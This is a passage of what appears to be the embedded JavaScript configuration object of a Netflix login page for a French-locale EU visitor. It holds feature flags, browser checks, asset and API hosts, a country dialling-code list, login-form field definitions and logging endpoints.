                  show_kr_footer_disclaimer: false,
                  showLegalContactsLink: true,
                  inAppIOSSignupSupport: true,
                  regPageSimplifiedMessaging: false,
                  minimum_verification_age: "18",
                  payment_card_number_first: false,
                  phone_sms_consent_enabled: true,
                  signup_tou_region: "eu",
                  signup_tou_checkbox: false,
                  signup_tou_has_minimized_consents: false,
                  partner_connect_tou_region: "eu",
                  partner_connect_tou_checkbox: false,
                  hide_country_in_footer_and_title: false,
                  redirect_odp_to_info: false,
                  pin_required_min_age: "",
                  pin_reset_on_non_pin_content: false,
                  preTaxDisclaimerOnPrice: false,
                  showRedeemGiftInFooter: true,
                  showGiftLandingLink: true,
                  force_hawkeye_cookie: false,
                  buyGiftCardOnlineLink:
                    "https:\x2F\x2Fstartselect.com\x2Fnetflix",
                  require_additional_cookie_consent: true,
                  override_maturity_names_little_kids: "",
                  override_maturity_names_older_kids: "",
                  override_maturity_names_teens: "",
                  override_maturity_names_adults: "",
                  override_maturity_names_restricted: "",
                  maturity_toggle_by_label: false,
                  cancelBundleUponPartnerPause: false,
                  hide_free_trial_button_label: false,
                  free_trial_eligible: false,
                  show_language_disclaimer: false,
                  cookie_disclosure_text_type: "eu",
                  show_start_paid_membership_except_ppp: false,
                  show_buy_now_cta: false,
                  should_show_extra_member_new_tag: true,
                  should_show_paid_locations_new_tag: false,
                  show_footer_guarantee_link: true,
                  show_footer_do_not_sell_info_link: false,
                  show_footer_privacy_statement_text: false,
                  show_footer_netflix_shop_link: true,
                  allow: true,
                  use_launch_url_account_management: false,
                  use_launch_url_cancel_page: false,
                },
              },
              type: "Model",
            },
            assetHosts: {
              data: {
                ASSETS_HOST: "https:\x2F\x2Fassets.nflxext.com",
                ASSETS_PATH:
                  "https:\x2F\x2Fassets.nflxext.com\x2Fweb\x2Fffe\x2Fwp\x2F",
                IMGPATH: "https:\x2F\x2Fassets.nflxext.com\x2Fen_us",
                CDNPATH: "https:\x2F\x2Fassets.nflxext.com\x2Fffe\x2Fsiteui",
              },
              type: "Model",
            },
            showCookieDisclosure: { data: false, type: "Model" },
            truths: {
              data: {
                isAdsPlanAvailable: false,
                shouldShowDoNotSellInfoLink: false,
                isInEU: true,
                shouldShowAdChoicesLink: true,
                isIELt12: false,
                isIELt10: false,
                isIELt9: false,
                isIELt8: false,
                isIpadSafariLt8: false,
                isSafariLt8: false,
                isSafariGt5: false,
                isChromeLt47: false,
                isAndroidBrowserLt4: false,
                isIELt9AndIpadLt8: false,
                isBrowserFirefox: false,
                isBrowserEdge: false,
                isBrowserIE: false,
                isBrowserChrome: true,
                isBrowserSafari: false,
                isBrowserOpera: false,
                isAutomation: false,
                isBaselineCluster: false,
                takesProdTraffic: true,
                masquerading: false,
                inApp: false,
                showCookieDisclosure: false,
                showCompatibilityDisclosure: false,
                showDisclosures: false,
                windowOnErrorLoggingEnabled: true,
                consolLoggingEnabled: true,
                extendedDiacriticsLanguage: false,
                isGreekAndSafari: false,
                cursiveScript: false,
                performanceMeasurementsEnabled: false,
                devCommandLineEnabled: false,
                showDevInfoConsole: false,
                shouldAutofillSignup: false,
                logBrowserPerformance: false,
                useServiceWorker: false,
                proxyRequestsThroughMemberAPI: false,
                logDetailedReactErrors: true,
                isOpenInPromptEligible: false,
                showOpenInAppPrompt: false,
                enableProfileTransferAnimation: false,
                isInternal: false,
                logCriticalResourceTiming: true,
                isBrowseAllowed: false,
                isAdsPlan: false,
                canActivateProfileTransfers: false,
                canManageAddOns: true,
                showRatings: true,
                lazyLoadLolomoDOM: true,
                currentProfileIsKids: false,
                showKoreanMaturityRatings: false,
                showCommonSense: false,
                showBroadcaster: false,
                descriptiveTranscriptEnabled: true,
                showKidsLink: false,
                inAppNotificationsPollingEnabled: true,
                profileOnrampEnabled: true,
                isCl2LoggingEnabledForDiscoveryPlayback: true,
                renoEnabled: true,
                websocketsEnabled: true,
                nrtsEnabled: true,
                dynamicMessagesEnabled: true,
                identifierCheckEnabled: true,
                akiraTtlEnabled: true,
                xhrHooksEnabled: true,
                profileMisMatchDetectionEnabled: true,
                forceStaticBillboards: false,
                volatileBillboardsEnabled: true,
                enablePushNotifications: false,
                latestTabFirstInNav: false,
                isTop10Supported: true,
                isCreatorHomeEnabled: true,
                showHeaderNotifications: true,
                showAdultSwitchButton: false,
                showSwitchButton: false,
                disableCollectionsUma: false,
                enableCreatorHome: false,
                logPrefetchRowsTTLAndError: true,
                enablePageTitles: true,
                enableAvifImageFormat: false,
                enableDeppSearch: true,
                enableKidsBrandRealignment: true,
                enableAdtechPpid: false,
                shouldShowLiveFastPath: false,
                isLiveEpisodicDiscoveryEnabled: true,
                isCtaMessagingEnabled: true,
                shouldUseLiveEventTaglines: false,
                enableAkiraSSR: false,
                isLiveLolomoPrefetchDisabled: false,
                enableGenreModalSorting: true,
                enableGenreModalAro: true,
                enableGenrePageGallerySorting: true,
                enableGenrePageGalleryView: true,
                enableDeppHome: false,
                disableGenreModal: false,
                enableBrowseByLanguageSorting: true,
                ANONYMOUS: true,
                CURRENT_MEMBER: false,
                FORMER_MEMBER: false,
                NEVER_MEMBER: false,
                isPlaybackAllowed: false,
                mdx2Enabled: true,
                mdxEnabledWithTestAccount: false,
                requiresNFPlayer: true,
                playbackAdvisoriesEnabled: true,
                skipCreditsEnabled: true,
                playerUIMilestonesEnabled: false,
                seamlessPlaybackEnabledForUI: true,
                isPlayerPerformanceReportingEnabled: true,
                reportAProblemControlEnabled: true,
                playerUseUmaContainer: true,
                cropContentLetterboxing: true,
                preferUnletterboxedContent: true,
                callVideoPlayerEngageMethod: true,
                enableProductizedPlayerUI: false,
                showUpsellLegalDisclaimer: false,
                playbackSpeedEnabled: true,
                reportAProblemShowSensitivityCheckbox: true,
                useDGSContentPreviewPin: true,
                useDGSDisplayCodeInterstitial: true,
                playerPauseAdsAlphaEnabled: true,
                playerInterstitialDisabled: false,
                playerErrorInterstitialDisabled: false,
                playerModularAdsEnabled: true,
                playerModularAdsCollapseHiddenControls: true,
                isIosInAppSourced: false,
                redirectOnIosInAppSourced: false,
                showReferralLegacyModal: false,
                isLcfmJpExperienceEnabled: false,
                isSimpleDroid: false,
                isGiftCardFlow: false,
                shouldShowEmailVerifiedBanner: false,
                shouldShowEmailVerifyFailedBanner: false,
                isGiftCardMemberMode: false,
                isSignupSimplicity: false,
                isMemberSimplicity: false,
                isOnboardingSimplicity: false,
                isModernizedOnboarding: false,
                isPartnerConnectSimplicity: false,
                isBeneficiaryGraduate: false,
                isPartnerBilled: false,
                blockAndroidIntent: false,
                mockPaymentRequestEnabled: false,
                mockItunesPaymentEnabled: false,
                isInApp: false,
                isIOSInApp: false,
                isReferralSignupFlow: false,
                showPartnerHeader: false,
                isValidOriginalsLinkCountry: false,
                isNonMemberManualFontDetectionNeeded: true,
                isLanguageSelectorInHeader: true,
                require_additional_cookie_consent: true,
                includeOneTrustScript: true,
                forceOneTrustEnglishLocalization: false,
                shouldIncludeLanguageDisclaimer: false,
                isAdsPlanRichBannerEnabled: false,
                isAdsLandingRedirectEnabled: false,
                isReferredByAndroidApp: false,
                isClcsSignup: false,
                isClipsDeepLink: false,
                isExtrasDeepLink: false,
                isSupplementalDeepLink: false,
                isNmContentPage: false,
                isNmTitlePage: false,
                logHighCardinalityTitlePageMetrics: false,
                isNmCollectionsPage: false,
                showNmCollectionsPages: true,
                hideExternalLogin: false,
                clearMslDataOnLogout: true,
                isVideoMerchEnabled: true,
                hasVideoMerchInBob: true,
                hasVideoMerchInJaw: true,
                userDisabledVideoMerchInSettings: false,
                isArabic: false,
                isThai: false,
                useManualFontDetection: false,
                mopVerificationForChangeEmailEnabled: true,
                fromIOSApp: false,
                isProfileTransferPage: false,
                isiOSOpenExternalLinkEnabled: true,
                isAllocatedToGamesParentalControls: true,
                useClcsViewingRestrictionsMFA: true,
                isAllocatedToNotificationSettingsRedesign: true,
                isCloudGamesEnabled: true,
                isCloudGamesFriendsEnabled: false,
                isCloudGamesSocialPlayerActionsEnabled: true,
                isControllerConnectHelpPageEnabled: false,
                getCrossGameDiscoveryGames: [
                  81984005, 81786495, 82018641, 81684457, 81946667, 81993046,
                  82127407, 82089527,
                ],
                enableGamesTab: true,
                isGamesInDeppSearchEnabled: true,
                isContinuePlayingGameEnabled: false,
              },
            },
            pageProperties: {
              data: {
                clPageName: "clcsLayout",
                title: "Netflix",
                headProperties: { checkFireBotBeacons: true },
              },
              type: "Model",
            },
            services: {
              data: {
                api: {
                  protocol: "https",
                  hostname: "www.netflix.com",
                  name: "api",
                  path: ["api", "shakti"],
                  apiRoot: "api",
                },
                akiraBuildIdentifier: {
                  protocol: "https",
                  hostname: "www.netflix.com",
                  name: "akiraBuildIdentifier",
                  path: ["\x2Fakira\x2FbuildIdentifier"],
                },
                memberapi: {
                  protocol: "https",
                  hostname: "www.netflix.com",
                  path: ["\x2Fnq\x2Fwebsite\x2Fmemberapi\x2Frelease"],
                  isNodequark: true,
                },
              },
              type: "Model",
            },
            consolidatedLogging: {
              data: {
                loggingConstants: {
                  pageName: "clcsLayout",
                  locale: "fr-FR",
                  sessionLength: 30,
                  uiMode: "nonmember",
                  ownerToken: null,
                  "accept-language": "",
                },
                enabled: true,
              },
              type: "Model",
            },
            evidon: { data: {}, type: "Model" },
            countryCodes: {
              data: {
                codes: [
                  { id: "AF", code: "93", name: "Afghanistan" },
                  { id: "AX", code: "358", name: "\u00C5land\x20Islands" },
                  { id: "AL", code: "355", name: "Albania" },
                  { id: "DZ", code: "213", name: "Algeria" },
                  { id: "AS", code: "1", name: "American\x20Samoa" },
                  { id: "AD", code: "376", name: "Andorra" },
                  { id: "AO", code: "244", name: "Angola" },
                  { id: "AI", code: "1", name: "Anguilla" },
                  { id: "AQ", code: "672", name: "Antarctica" },
                  { id: "AG", code: "1", name: "Antigua\x20\x26\x20Barbuda" },
                  { id: "AR", code: "54", name: "Argentina" },
                  { id: "AM", code: "374", name: "Armenia" },
                  { id: "AW", code: "297", name: "Aruba" },
                  { id: "AU", code: "61", name: "Australia" },
                  { id: "AT", code: "43", name: "Austria" },
                  { id: "AZ", code: "994", name: "Azerbaijan" },
                  { id: "BS", code: "1", name: "Bahamas" },
                  { id: "BH", code: "973", name: "Bahrain" },
                  { id: "BD", code: "880", name: "Bangladesh" },
                  { id: "BB", code: "1", name: "Barbados" },
                  { id: "BY", code: "375", name: "Belarus" },
                  { id: "BE", code: "32", name: "Belgium" },
                  { id: "BZ", code: "501", name: "Belize" },
                  { id: "BJ", code: "229", name: "Benin" },
                  { id: "BM", code: "1", name: "Bermuda" },
                  { id: "BT", code: "975", name: "Bhutan" },
                  { id: "BO", code: "591", name: "Bolivia" },
                  {
                    id: "BA",
                    code: "387",
                    name: "Bosnia\x20\x26\x20Herzegovina",
                  },
                  { id: "BW", code: "267", name: "Botswana" },
                  { id: "BV", code: "47", name: "Bouvet\x20Island" },
                  { id: "BR", code: "55", name: "Brazil" },
                  {
                    id: "IO",
                    code: "246",
                    name: "British\x20Indian\x20Ocean\x20Territory",
                  },
                  { id: "VG", code: "1", name: "British\x20Virgin\x20Islands" },
                  { id: "BN", code: "673", name: "Brunei" },
                  { id: "BG", code: "359", name: "Bulgaria" },
                  { id: "BF", code: "226", name: "Burkina\x20Faso" },
                  { id: "BI", code: "257", name: "Burundi" },
                  { id: "KH", code: "855", name: "Cambodia" },
                  { id: "CM", code: "237", name: "Cameroon" },
                  { id: "CA", code: "1", name: "Canada" },
                  { id: "CV", code: "238", name: "Cape\x20Verde" },
                  { id: "BQ", code: "599", name: "Caribbean\x20Netherlands" },
                  { id: "KY", code: "1", name: "Cayman\x20Islands" },
                  {
                    id: "CF",
                    code: "236",
                    name: "Central\x20African\x20Republic",
                  },
                  { id: "TD", code: "235", name: "Chad" },
                  { id: "CL", code: "56", name: "Chile" },
                  { id: "CN", code: "86", name: "China" },
                  { id: "CX", code: "61", name: "Christmas\x20Island" },
                  {
                    id: "CC",
                    code: "61",
                    name: "Cocos\x20\x28Keeling\x29\x20Islands",
                  },
                  { id: "CO", code: "57", name: "Colombia" },
                  { id: "KM", code: "269", name: "Comoros" },
                  { id: "CG", code: "242", name: "Congo\x20-\x20Brazzaville" },
                  { id: "CD", code: "243", name: "Congo\x20-\x20Kinshasa" },
                  { id: "CK", code: "682", name: "Cook\x20Islands" },
                  { id: "CR", code: "506", name: "Costa\x20Rica" },
                  { id: "CI", code: "225", name: "C\u00F4te\x20d\u2019Ivoire" },
                  { id: "HR", code: "385", name: "Croatia" },
                  { id: "CU", code: "53", name: "Cuba" },
                  { id: "AN", code: "599", name: "Cura\u00E7ao" },
                  { id: "CW", code: "599", name: "Cura\u00E7ao" },
                  { id: "CY", code: "357", name: "Cyprus" },
                  { id: "CZ", code: "420", name: "Czechia" },
                  { id: "DK", code: "45", name: "Denmark" },
                  { id: "DJ", code: "253", name: "Djibouti" },
                  { id: "DM", code: "1", name: "Dominica" },
                  { id: "DO", code: "1", name: "Dominican\x20Republic" },
                  { id: "EC", code: "593", name: "Ecuador" },
                  { id: "EG", code: "20", name: "Egypt" },
                  { id: "SV", code: "503", name: "El\x20Salvador" },
                  { id: "GQ", code: "240", name: "Equatorial\x20Guinea" },
                  { id: "ER", code: "291", name: "Eritrea" },
                  { id: "EE", code: "372", name: "Estonia" },
                  { id: "SZ", code: "268", name: "Eswatini" },
                  { id: "ET", code: "251", name: "Ethiopia" },
                  { id: "FK", code: "500", name: "Falkland\x20Islands" },
                  { id: "FO", code: "298", name: "Faroe\x20Islands" },
                  { id: "FJ", code: "679", name: "Fiji" },
                  { id: "FI", code: "358", name: "Finland" },
                  { id: "FR", code: "33", name: "France" },
                  { id: "GF", code: "594", name: "French\x20Guiana" },
                  { id: "PF", code: "689", name: "French\x20Polynesia" },
                  {
                    id: "TF",
                    code: "262",
                    name: "French\x20Southern\x20Territories",
                  },
                  { id: "GA", code: "241", name: "Gabon" },
                  { id: "GM", code: "220", name: "Gambia" },
                  { id: "GE", code: "995", name: "Georgia" },
                  { id: "DE", code: "49", name: "Germany" },
                  { id: "GH", code: "233", name: "Ghana" },
                  { id: "GI", code: "350", name: "Gibraltar" },
                  { id: "GR", code: "30", name: "Greece" },
                  { id: "GL", code: "299", name: "Greenland" },
                  { id: "GD", code: "1", name: "Grenada" },
                  { id: "GP", code: "590", name: "Guadeloupe" },
                  { id: "GU", code: "1", name: "Guam" },
                  { id: "GT", code: "502", name: "Guatemala" },
                  { id: "GG", code: "44", name: "Guernsey" },
                  { id: "GN", code: "224", name: "Guinea" },
                  { id: "GW", code: "245", name: "Guinea-Bissau" },
                  { id: "GY", code: "592", name: "Guyana" },
                  { id: "HT", code: "509", name: "Haiti" },
                  {
                    id: "HM",
                    code: "672",
                    name: "Heard\x20\x26\x20McDonald\x20Islands",
                  },
                  { id: "HN", code: "504", name: "Honduras" },
                  {
                    id: "HK",
                    code: "852",
                    name: "Hong\x20Kong\x20SAR\x20China",
                  },
                  { id: "HU", code: "36", name: "Hungary" },
                  { id: "IS", code: "354", name: "Iceland" },
                  { id: "IN", code: "91", name: "India" },
                  { id: "ID", code: "62", name: "Indonesia" },
                  { id: "IR", code: "98", name: "Iran" },
                  { id: "IQ", code: "964", name: "Iraq" },
                  { id: "IE", code: "353", name: "Ireland" },
                  { id: "IM", code: "44", name: "Isle\x20of\x20Man" },
                  { id: "IL", code: "972", name: "Israel" },
                  { id: "IT", code: "39", name: "Italy" },
                  { id: "JM", code: "1", name: "Jamaica" },
                  { id: "JP", code: "81", name: "Japan" },
                  { id: "JE", code: "44", name: "Jersey" },
                  { id: "JO", code: "962", name: "Jordan" },
                  { id: "KZ", code: "7", name: "Kazakhstan" },
                  { id: "KE", code: "254", name: "Kenya" },
                  { id: "KI", code: "686", name: "Kiribati" },
                  { id: "XK", code: "383", name: "Kosovo" },
                  { id: "KW", code: "965", name: "Kuwait" },
                  { id: "KG", code: "996", name: "Kyrgyzstan" },
                  { id: "LA", code: "856", name: "Laos" },
                  { id: "LV", code: "371", name: "Latvia" },
                  { id: "LB", code: "961", name: "Lebanon" },
                  { id: "LS", code: "266", name: "Lesotho" },
                  { id: "LR", code: "231", name: "Liberia" },
                  { id: "LY", code: "218", name: "Libya" },
                  { id: "LI", code: "423", name: "Liechtenstein" },
                  { id: "LT", code: "370", name: "Lithuania" },
                  { id: "LU", code: "352", name: "Luxembourg" },
                  { id: "MO", code: "853", name: "Macao\x20SAR\x20China" },
                  { id: "MG", code: "261", name: "Madagascar" },
                  { id: "MW", code: "265", name: "Malawi" },
                  { id: "MY", code: "60", name: "Malaysia" },
                  { id: "MV", code: "960", name: "Maldives" },
                  { id: "ML", code: "223", name: "Mali" },
                  { id: "MT", code: "356", name: "Malta" },
                  { id: "MH", code: "692", name: "Marshall\x20Islands" },
                  { id: "MQ", code: "596", name: "Martinique" },
                  { id: "MR", code: "222", name: "Mauritania" },
                  { id: "MU", code: "230", name: "Mauritius" },
                  { id: "YT", code: "262", name: "Mayotte" },
                  { id: "MX", code: "52", name: "Mexico" },
                  { id: "FM", code: "691", name: "Micronesia" },
                  { id: "MD", code: "373", name: "Moldova" },
                  { id: "MC", code: "377", name: "Monaco" },
                  { id: "MN", code: "976", name: "Mongolia" },
                  { id: "ME", code: "382", name: "Montenegro" },
                  { id: "MS", code: "1", name: "Montserrat" },
                  { id: "MA", code: "212", name: "Morocco" },
                  { id: "MZ", code: "258", name: "Mozambique" },
                  { id: "MM", code: "95", name: "Myanmar\x20\x28Burma\x29" },
                  { id: "NA", code: "264", name: "Namibia" },
                  { id: "NR", code: "674", name: "Nauru" },
                  { id: "NP", code: "977", name: "Nepal" },
                  { id: "NL", code: "31", name: "Netherlands" },
                  { id: "NC", code: "687", name: "New\x20Caledonia" },
                  { id: "NZ", code: "64", name: "New\x20Zealand" },
                  { id: "NI", code: "505", name: "Nicaragua" },
                  { id: "NE", code: "227", name: "Niger" },
                  { id: "NG", code: "234", name: "Nigeria" },
                  { id: "NU", code: "683", name: "Niue" },
                  { id: "NF", code: "672", name: "Norfolk\x20Island" },
                  {
                    id: "MP",
                    code: "1",
                    name: "Northern\x20Mariana\x20Islands",
                  },
                  { id: "KP", code: "850", name: "North\x20Korea" },
                  { id: "MK", code: "389", name: "North\x20Macedonia" },
                  { id: "NO", code: "47", name: "Norway" },
                  { id: "OM", code: "968", name: "Oman" },
                  { id: "PK", code: "92", name: "Pakistan" },
                  { id: "PW", code: "680", name: "Palau" },
                  { id: "PS", code: "970", name: "Palestinian\x20Territories" },
                  { id: "PA", code: "507", name: "Panama" },
                  { id: "PG", code: "675", name: "Papua\x20New\x20Guinea" },
                  { id: "PY", code: "595", name: "Paraguay" },
                  { id: "PE", code: "51", name: "Peru" },
                  { id: "PH", code: "63", name: "Philippines" },
                  { id: "PN", code: "64", name: "Pitcairn\x20Islands" },
                  { id: "PL", code: "48", name: "Poland" },
                  { id: "PT", code: "351", name: "Portugal" },
                  { id: "PR", code: "1", name: "Puerto\x20Rico" },
                  { id: "QA", code: "974", name: "Qatar" },
                  { id: "RE", code: "262", name: "R\u00E9union" },
                  { id: "RO", code: "40", name: "Romania" },
                  { id: "RU", code: "7", name: "Russia" },
                  { id: "RW", code: "250", name: "Rwanda" },
                  { id: "WS", code: "685", name: "Samoa" },
                  { id: "SM", code: "378", name: "San\x20Marino" },
                  {
                    id: "ST",
                    code: "239",
                    name: "S\u00E3o\x20Tom\u00E9\x20\x26\x20Pr\u00EDncipe",
                  },
                  { id: "SA", code: "966", name: "Saudi\x20Arabia" },
                  { id: "SN", code: "221", name: "Senegal" },
                  { id: "RS", code: "381", name: "Serbia" },
                  { id: "SC", code: "248", name: "Seychelles" },
                  { id: "SL", code: "232", name: "Sierra\x20Leone" },
                  { id: "SG", code: "65", name: "Singapore" },
                  { id: "SX", code: "1", name: "Sint\x20Maarten" },
                  { id: "SK", code: "421", name: "Slovakia" },
                  { id: "SI", code: "386", name: "Slovenia" },
                  { id: "SB", code: "677", name: "Solomon\x20Islands" },
                  { id: "SO", code: "252", name: "Somalia" },
                  { id: "ZA", code: "27", name: "South\x20Africa" },
                  {
                    id: "GS",
                    code: "500",
                    name: "South\x20Georgia\x20\x26\x20South\x20Sandwich\x20Islands",
                  },
                  { id: "KR", code: "82", name: "South\x20Korea" },
                  { id: "SS", code: "211", name: "South\x20Sudan" },
                  { id: "ES", code: "34", name: "Spain" },
                  { id: "LK", code: "94", name: "Sri\x20Lanka" },
                  { id: "BL", code: "590", name: "St.\x20Barth\u00E9lemy" },
                  { id: "SH", code: "290", name: "St.\x20Helena" },
                  {
                    id: "KN",
                    code: "1",
                    name: "St.\x20Kitts\x20\x26\x20Nevis",
                  },
                  { id: "LC", code: "1", name: "St.\x20Lucia" },
                  { id: "MF", code: "590", name: "St.\x20Martin" },
                  {
                    id: "PM",
                    code: "508",
                    name: "St.\x20Pierre\x20\x26\x20Miquelon",
                  },
                  {
                    id: "VC",
                    code: "1",
                    name: "St.\x20Vincent\x20\x26\x20Grenadines",
                  },
                  { id: "SD", code: "249", name: "Sudan" },
                  { id: "SR", code: "597", name: "Suriname" },
                  {
                    id: "SJ",
                    code: "47",
                    name: "Svalbard\x20\x26\x20Jan\x20Mayen",
                  },
                  { id: "SE", code: "46", name: "Sweden" },
                  { id: "CH", code: "41", name: "Switzerland" },
                  { id: "SY", code: "963", name: "Syria" },
                  { id: "TW", code: "886", name: "Taiwan" },
                  { id: "TJ", code: "992", name: "Tajikistan" },
                  { id: "TZ", code: "255", name: "Tanzania" },
                  { id: "TH", code: "66", name: "Thailand" },
                  { id: "TL", code: "670", name: "Timor-Leste" },
                  { id: "TG", code: "228", name: "Togo" },
                  { id: "TK", code: "690", name: "Tokelau" },
                  { id: "TO", code: "676", name: "Tonga" },
                  { id: "TT", code: "1", name: "Trinidad\x20\x26\x20Tobago" },
                  { id: "TN", code: "216", name: "Tunisia" },
                  { id: "TR", code: "90", name: "T\u00FCrkiye" },
                  { id: "TM", code: "993", name: "Turkmenistan" },
                  {
                    id: "TC",
                    code: "1",
                    name: "Turks\x20\x26\x20Caicos\x20Islands",
                  },
                  { id: "TV", code: "688", name: "Tuvalu" },
                  { id: "UG", code: "256", name: "Uganda" },
                  { id: "UA", code: "380", name: "Ukraine" },
                  { id: "AE", code: "971", name: "United\x20Arab\x20Emirates" },
                  { id: "GB", code: "44", name: "United\x20Kingdom" },
                  { id: "US", code: "1", name: "United\x20States" },
                  { id: "UY", code: "598", name: "Uruguay" },
                  { id: "VI", code: "1", name: "U.S.\x20Virgin\x20Islands" },
                  { id: "UZ", code: "998", name: "Uzbekistan" },
                  { id: "VU", code: "678", name: "Vanuatu" },
                  { id: "VA", code: "379", name: "Vatican\x20City" },
                  { id: "VE", code: "58", name: "Venezuela" },
                  { id: "VN", code: "84", name: "Vietnam" },
                  { id: "WF", code: "681", name: "Wallis\x20\x26\x20Futuna" },
                  { id: "EH", code: "212", name: "Western\x20Sahara" },
                  { id: "YE", code: "967", name: "Yemen" },
                  { id: "ZM", code: "260", name: "Zambia" },
                  { id: "ZW", code: "263", name: "Zimbabwe" },
                ],
              },
              type: "AUIModel",
            },
            flow: {
              data: {
                moneyballPaths: {
                  verifyIdentity: "\x2Fverifyidentity",
                  verifyCode: "\x2Fverifycode",
                  confirmMembershipStarted: "\x2Forderfinal",
                  welcome: "\x2F",
                  selectProfile: "\x2Fbrowse",
                  memberHome: "\x2Fbrowse",
                  signupUnavailable: "\x2F",
                  comingSoon: "\x2F",
                  inapplogin: "\x2Finapplogin",
                  idealRestore: "\x2Fconfirm",
                  confirm: "\x2Fconfirm",
                  redirect: "",
                  login: "\x2Flogin",
                  loginOtpEntry: "\x2Flogin\x2Fcode",
                  signupBlocked: "\x2FsignupBlocked",
                  tvLoginSuccess: "\x2Ftv\x2Fout\x2Fsuccess",
                  maintenanceWelcome: "\x2F",
                  unsupportedWelcome: "\x2F",
                  maintenanceLogin: "\x2Flogin",
                  maintenanceLogout: "\x2Flogout",
                  enterPasswordReset: "\x2Floginhelp",
                  register: "\x2Fgetstarted",
                  registration: "\x2Fgetstarted",
                  enterTvLoginRendezvousCode: "\x2Ftv8",
                },
                mode: "login",
                flwssn: "fa88b66c-0a50-4b93-8937-8f6bd9b97d7c",
                netflixClientPlatform: "browser",
                flow: "websiteSignUp",
                edgeFields: null,
                fields: {
                  csPhoneNumber: {
                    fieldType: "String",
                    value: "0805\x2098\x2006\x2066",
                  },
                  rememberMe: { fieldType: "Boolean", value: true },
                  nextPage: {
                    hidden: true,
                    required: false,
                    fieldType: "String",
                  },
                  isTvLogin: { fieldType: "Boolean", value: false },
                  userLoginId: {
                    fieldType: "String",
                    maxLength: 50,
                    minLength: 5,
                  },
                  password: {
                    fieldType: "String",
                    maxLength: 60,
                    minLength: 4,
                    validationRegex: "\x5E\x28\x3F\x21\\s\x2A\x24\x29.\x2B",
                  },
                  countryCode: { fieldType: "String" },
                  countryIsoCode: { fieldType: "String" },
                  isPhoneNumberLoginHoldback: {
                    fieldType: "Boolean",
                    value: true,
                  },
                  recaptchaSitekey: {
                    fieldType: "String",
                    value: "6Lf8hrcUAAAAAIpQAFW2VFjtiYnThOjZOA5xvLyR",
                  },
                  recaptchaResponseToken: { fieldType: "String" },
                  recaptchaError: {
                    hidden: true,
                    required: false,
                    fieldType: "String",
                  },
                  recaptchaResponseTime: {
                    hidden: true,
                    required: false,
                    fieldType: "Numeric",
                  },
                  loginAction: {
                    fieldType: "Action",
                    withFields: [
                      "rememberMe",
                      "nextPage",
                      "userLoginId",
                      "password",
                      "countryCode",
                      "countryIsoCode",
                      "recaptchaResponseToken",
                      "recaptchaError",
                      "recaptchaResponseTime",
                    ],
                  },
                  sendLoginOtpAction: {
                    fieldType: "Action",
                    withFields: [
                      "userLoginId",
                      "countryCode",
                      "countryIsoCode",
                      "recaptchaResponseToken",
                      "recaptchaError",
                      "recaptchaResponseTime",
                    ],
                  },
                  startingDisplayEnum: {
                    readOnly: true,
                    fieldType: "String",
                    value: "SHOW_OTP_SHOW_PASSWORD",
                  },
                  csWebsiteUrl: {
                    fieldType: "String",
                    value: "http:\x2F\x2Fhelp.netflix.com",
                  },
                  abAllocations: [],
                  isHellfireEligible: {
                    hidden: true,
                    fieldType: "Boolean",
                    value: true,
                  },
                  moneyballSessionUuid: {
                    hidden: true,
                    readOnly: true,
                    fieldType: "String",
                    value: "ac1d0095-2ddc-4658-af5d-a22495050fb8",
                  },
                },
                adaptiveFields: {
                  vlv: {
                    assets: {
                      background:
                        "background.png",
                    },
                  },
                  debug: "",
                  sessionData: "",
                },
                initialPathname: "\x2Flogin\x3Flocale\x3Dfr-FR",
                trackingInfo: {
                  flow: "websiteSignUp",
                  mode: "login",
                  actions: ["loginAction", "sendLoginOtpAction"],
                },
              },
              type: "Model",
            },
            fastProps: {
              data: {
                "netflix.shakti.hellfireLogin.enabled": null,
                "shakti.safeRedirectHostnames": [
                  "netflix.com",
                  "www.netflix.com",
                  "tudum.netflix.com",
                  "help.netflix.com",
                ],
                "shakti.ntlendpoint.url":
                  "https:\x2F\x2Fwww.netflix.com\x2Flog\x2Fwww\x2F1",
                "netflix.shakti.signup.debug.adTech.paths": [
                  "\x2FsimpleSetup\x2Forderfinal",
                ],
                "netflix.shakti.signup.debug.adTech.enabled": true,
                "netflix.ui.clcs.fullPage.startAlignment": true,
                "netflix.shakti.clcs.navigateDefault.throwErrorOnUnsafeRedirectURL": true,
                "shakti.graphql.pre-persisted-queries.enable": true,
                "shakti.ntl.enabled": true,
                "netflix.window.onerror.max.count": 10,
                "gx.payments.recaptcha.legacy.js.api.enabled": null,
                "netflix.ui.signup.decipherSurvey.environment": "production",
                "netflix.ui.signup.decipherSurvey.clickGlassToClose.enabled": true,
                "shakti.clear.cookies.on.403.client": true,
                "shakti.consolidated.logging.enabled": true,
                "shakti.consolidatedLogging.source": "www",
                "shakti.consolidatedLogging.sendRetries": 5,
                "shakti.consolidatedLogging.sendBackoffMs": 1000,
                "shakti.consolidatedLogging.batchIntervalMs": 5000,
                "shakti.consolidatedLogging.batchSize": 20,
                "shakti.consolidatedLogging.userInputTime": 1000,
                "shakti.graphql.clientUrl":
                  "https:\x2F\x2Fweb.prod.cloud.netflix.com\x2Fgraphql",
                "shakti.graphql.serverVip": "bfgstreaming-secure",
                "shakti.graphql.serverVipSecure": true,
                "graphql.uri.override": null,
                NETFLIX_APP: "nq_website_nonmember",
                "shakti.webVitals.enabledApps": [
                  "nq_website_core",
                  "nq_website_pulse",
                  "nq_website_nonmember",
                  "nq_website_akira",
                  "nq_website_experiences",
                ],
                "shakti.accessibilityLoggingEnabled": true,
                "shakti.cookies.autoExtendCookiesMaxAge": 7776000,
                "web.ui.fonts.nkufi.timeout.ms": 5000,
                "web.ui.fonts.graphik.timeout.ms": 5000,
                "web.ui.fonts.netflix.sans.timeout.ms": 5000,
                "shakti.consolidatedLogging.endpointBasePath":
                  "https:\x2F\x2Flogs.netflix.com\x2Flog",
                "shakti.consolidatedLogging.criticalEndpointUrl":
                  "https:\x2F\x2Fwww.netflix.com\x2Flog",
                "shakti.consolidatedLogging.fallbackUrl":
                  "https:\x2F\x2Fwww.netflix.com\x2Flog\x2Fwww\x2Fcl\x2F2\x20",
                NETFLIX_STACK: "prod",
                "ui.iframeCommunicator.maxLifetimeMs": 10000,
                "ui.iframeCommunicator.isActive": true,
                "ui.iframeCommunicator.bwaTracking.isActive": false,
                "ui.iframeCommunicator.locations.aidsvc":
                  "https:\x2F\x2Faidsvc.netflix.com\x2Fx",
                "web.ui.missing_strings.enabled": true,
                "netflix.shakti.payment.publickey.digicertEndpoint":
                  "https:\x2F\x2Fncds.nflxext.com\x2Fv1\x2F2\x2Fjsonp\x2Fcurrent",
                "netflix.ui.payments.tmx.successListenerDisabled": null,
